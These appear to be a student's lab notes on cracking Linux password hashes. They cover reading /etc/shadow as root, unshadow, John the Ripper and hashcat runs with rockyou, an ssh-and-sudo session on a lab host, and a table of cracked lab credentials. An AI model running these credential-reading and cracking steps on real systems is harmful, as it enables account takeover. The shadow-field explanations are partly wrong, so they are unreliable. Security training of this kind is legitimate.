
## Password hashes
- On target run as root

       tail -n 3 /etc/passwd
       tail -n 3 /etc/shadow

- /etc/shadow file is formated as followed:

       Username:$6$sA14$fdsghSDFGHre/dfg#=gdfg:13064:0:99999:7:::

- : used to divide fields.
- $ he second field (Username:SECOND FIELD:) to separate the hashing algorithm used, the salt used, and the password hash
- Username = username of account
- $6 = hashing algorithm used ($1 = MD5, $2a = Blowfish, $2y = Blowfish, $5 = SHA256, and $6 = SHA512)
- sA14 = the salt used to encrypt the hash (makes it harder to crack the hash)
- fdsghSDFGHre = The password hash generated using the Salt
- 13064 = minimum # of days between password changes
- 13064 = maximum # of days password is valid
- 7 = # of days prior to password expiration that user is warned

## Unshadow
- This tool is used to combine /etc/passwd and /etc/shadow files that is readable by password crackers

       unshadow etc_passwd.txt etc_shadow.txt > unshadowed.txt

## John The Rippe

       john unshadowed.txt -wordlist:/usr/share/wordlists/rockyou.txt
       john unshadowed.txt --show

## python 

       ssh peregrin.took@10.0.5.21
       sudo -i
       cat /etc/shadow | grep peregrin.took
       exit
       exit
       cat peregrin.shadow.txt
       python -c "from passlib.hash import sha512_crypt
       print(sha512_crypt.hash('galadrielarwen111',rounds=1000,salt='qIWlkSUTixsoFc/H'))"

## Hashcat
- Hashcat as a tool is arguably better than JtR. The following syntax is suggested
- Cracked hashes will show up in cracked.txt. the -m indicates the method or algorithm that produced the hash. Run hashcat -h, grepping for 1800 and you will see how that works. You will be using hashcat against other types of credentials in future.

       hashcat -m 1800 -a 0 -o cracked.txt unshadowed.txt /usr/share/wordlists/rockyou.txt
       cat cracked.txt


| user | password | service |
| -- | -- | -- |
| bilbo | Rivendell107 | httpd |
| bilbo.baggins | Frodo2013 | ssh | 
| frodo | 1Brandywine | httpd |
| frodo.baggins | Strider2020 | ssh |
| pippin | adminPippin | httpd |
| peregrin.took (wheel user) | 28Peregrin | ssh |
| samwise.gamgee | Mallorn79 | ssh |
| ------------- | -------------------------------- | ------------- |
| gandalf.grey | gandalfrockyou | ssh |
| boromir | BoRomir2000Z | ssh |
| galadriel | galadrielarwen111 | ssh |

- /etc/shadow file format https://www.cyberciti.biz/faq/understanding-etcshadow-file/
## Reflection
This lab was more or less straight forward. The problem I has was how long it took to crack the passwords because I was unable to access humpty dupty,.
